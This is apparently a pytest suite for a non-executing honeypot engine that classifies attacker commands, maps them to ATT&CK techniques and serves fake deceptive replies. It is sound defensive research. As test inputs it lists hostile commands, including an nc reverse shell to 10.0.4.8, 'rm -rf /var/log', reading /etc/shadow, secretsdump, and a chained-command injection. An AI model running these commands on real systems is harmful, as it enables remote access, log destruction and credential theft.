"""Tests for the contained, non-executing live-session engine."""

from __future__ import annotations

import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from gnsr.common.paths import PROCESSED_DIR  # noqa: E402
from gnsr.honeypot.live_session import LiveSessionEngine, VirtualHost  # noqa: E402
from gnsr.honeypot.semantic import SemanticArm  # noqa: E402


@pytest.fixture(scope="module")
def engine() -> LiveSessionEngine:
    """Hermetic: the semantic arm is off so the suite never needs a model server."""
    return LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="test-live", semantic=False
    )


def test_pipeline_classifies_and_returns_fake_terminal_response(engine) -> None:
    turn = engine.process("whoami")
    assert turn.session_id == "test-live"
    assert turn.index == 0
    assert turn.command == "whoami"
    assert turn.response == "root"
    assert turn.verdict in {"certain", "ambiguous", "unknown"}
    assert turn.action
    assert turn.latency_ms >= 0
    assert engine.host.history == ["whoami"]


def test_response_action_changes_only_virtual_host_state() -> None:
    host = VirtualHost()
    assert "shadow" not in host.run("ls /etc")
    host.apply_action("expose_credential_store")
    assert "shadow" in host.run("ls /etc")
    assert "synthetic-hash-not-usable" in host.run("cat /etc/shadow")


def test_commands_are_data_not_shell_execution() -> None:
    host = VirtualHost()
    result = host.run("whoami; touch /tmp/gnsr-live-marker")
    assert result.startswith("bash: whoami;: command not found")
    assert host.run("cat /tmp/gnsr-live-marker").endswith("No such file or directory")


def test_fake_file_operations_do_not_modify_any_files() -> None:
    host = VirtualHost()
    assert "no filesystem was changed" in host.run("touch /tmp/marker")
    assert "/tmp/marker" not in host.run("ls /tmp")


def test_input_is_bounded_to_one_line(engine) -> None:
    with pytest.raises(ValueError, match="512 characters"):
        engine.process("x" * 513)
    with pytest.raises(ValueError, match="control characters"):
        engine.process("whoami\x1b[2J")
    with pytest.raises(ValueError, match="must not be empty"):
        engine.process("   ")


# ---------------------------------------------------------------------------
# Deception coherence — the research variable
# ---------------------------------------------------------------------------
def test_coherence_accepts_either_the_behaviour_or_the_goal() -> None:
    """A surface is coherent if it is plausible for the behaviour OR the inferred goal.

    The strict Task 4.4 basis is the observed family. The goal basis exists because the
    token coarsening cannot see a command's target: `cat /etc/shadow` is `file_ops` by
    token but credential access by goal, so both a file share and a credential store are
    plausible surfaces for it.
    """
    host = VirtualHost()
    # strict behavioural basis
    assert host.is_coherent("expose_file_share", family="file_ops") is True
    assert host.is_coherent("expose_shell", family="shell") is True      # shell -> execution
    # goal basis: the tactic says credential access even though the token says file_ops
    assert host.is_coherent("expose_credential_store", family="file_ops") is False
    assert host.is_coherent("expose_credential_store", family="file_ops",
                            tactic="credential-access") is True
    # neither basis holds
    assert host.is_coherent("present_persistence_hook", family="file_ops") is False
    # stall and terminate elicit nothing, so they can never be coherent
    assert host.is_coherent("stall", family="file_ops") is False
    assert host.is_coherent("terminate", family="file_ops") is False
    assert host.is_coherent(None, family="file_ops") is False


def test_render_applies_the_surface_before_answering() -> None:
    """Regression: the policy must be visible in the reply the attacker is waiting on.

    `run` alone answers from a command-keyed table, so the computed policy could only
    ever change FUTURE listings — the honeypot read as inert and produced no visible
    deception. `render` applies the action first.
    """
    assert "Permission denied" in VirtualHost().run("cat /etc/shadow")
    host = VirtualHost()
    rendered = host.render("cat /etc/shadow", action="expose_credential_store",
                           family="file_ops", tactic="credential-access")
    assert "synthetic-hash-not-usable" in rendered
    assert "expose_credential_store" in host.revealed


def test_render_withholds_an_incoherent_deception() -> None:
    host = VirtualHost()
    rendered = host.render("cat /etc/shadow", action="present_persistence_hook",
                           family="file_ops")
    assert "Permission denied" in rendered
    assert host.revealed == []


def test_coherent_deception_appends_a_breadcrumb() -> None:
    """The lure points at the next diagnostic step, which is the intelligence half."""
    host = VirtualHost()
    rendered = host.render("cat /etc/shadow", action="expose_credential_store",
                           family="file_ops", tactic="credential-access")
    assert "rotation: disabled by ops" in rendered


# ---------------------------------------------------------------------------
# Intent surfacing
# ---------------------------------------------------------------------------
def test_turn_surfaces_the_inferred_intent(engine) -> None:
    turn = engine.process("cat /etc/shadow")
    assert turn.tactic_label, "an ATT&CK tactic label must reach the operator"
    assert turn.ttp and turn.ttp.startswith("T")
    assert turn.ttp_name
    assert turn.deception_applied in (True, False)


# ---------------------------------------------------------------------------
# Session accumulation
# ---------------------------------------------------------------------------
def test_session_accumulation_narrows_the_candidate_set() -> None:
    """The project's core question: does belief narrow as evidence accumulates?"""
    local = LiveSessionEngine.from_artifacts(PROCESSED_DIR, session_id="narrow",
                                             semantic=False)
    first = local.process("whoami")
    last = first
    for command in ("cat /etc/shadow", "sudo -l", "ps aux", "ip route",
                    "rm -rf /var/log", "nc -e /bin/sh 10.0.4.8 4444"):
        last = local.process(command)
    assert last.survivors < first.survivors


# ---------------------------------------------------------------------------
# Semantic arm (opt-in; skipped when the index or the embedding server is absent)
# ---------------------------------------------------------------------------
@pytest.fixture(scope="module")
def semantic_engine():
    arm = SemanticArm.load(PROCESSED_DIR)
    if not arm.available:
        pytest.skip("no embedding index present")
    if not arm.scores("whoami"):
        pytest.skip("embedding server unavailable")
    return LiveSessionEngine.from_artifacts(PROCESSED_DIR, session_id="sem", semantic=True)


def test_semantic_arm_is_used_and_fixes_the_shadow_verdict(semantic_engine) -> None:
    """The granular attributes cannot see the target; the semantic arm can.

    Task 4.3 measured embeddings as the strongest single arm, so the live path fuses
    them rather than running granular alone.
    """
    turn = semantic_engine.process("cat /etc/shadow")
    assert turn.semantic_used is True
    assert turn.ttp == "T1003.008"


def test_semantic_arm_outweighs_a_wrong_granular_top(semantic_engine) -> None:
    """Regression: at an even fusion the granular layer's WRONG top won.

    For `secretsdump.py -just-dc` the granular layer leads with T1070.004 (possibility
    0.691) while the semantic arm leads with the correct T1003.004 (cosine 0.669). At a
    50/50 split the wrong one narrowly won and the honeypot served a defence-evasion
    surface. The weight follows the Task 4.3 measurement (~2:1 for the semantic arm).
    """
    turn = semantic_engine.process("secretsdump.py -just-dc")
    assert turn.semantic_used is True
    assert turn.ttp == "T1003.004"
    assert turn.action == "expose_credential_store"


def test_fusion_weight_favours_the_measured_stronger_arm() -> None:
    """The granular signal carries less than half the weight, per Task 4.3."""
    engine = LiveSessionEngine.from_artifacts(PROCESSED_DIR, session_id="alpha",
                                              semantic=False)
    assert 0.0 < engine.alpha < 0.5


def test_reported_confidence_is_the_calibrated_consensus(engine) -> None:
    """Task 4.7 measured the max-product possibility as overconfident by ECE 0.632 while the
    similarity-weighted consensus reaches 0.022, so the consensus is the reported belief.

    The possibility is still carried separately because it ranks better and drives the
    planner — two aggregations, two jobs.
    """
    turn = engine.process("cat /etc/shadow")
    assert 0.0 <= turn.confidence <= 1.0
    assert 0.0 <= turn.possibility <= 1.0
    assert turn.confidence <= turn.possibility


def test_exit_closes_only_the_logical_session(engine) -> None:
    turn = engine.process("exit")
    assert turn.closed is True
    assert engine.closed is True
    with pytest.raises(RuntimeError, match="session is closed"):
        engine.process("whoami")
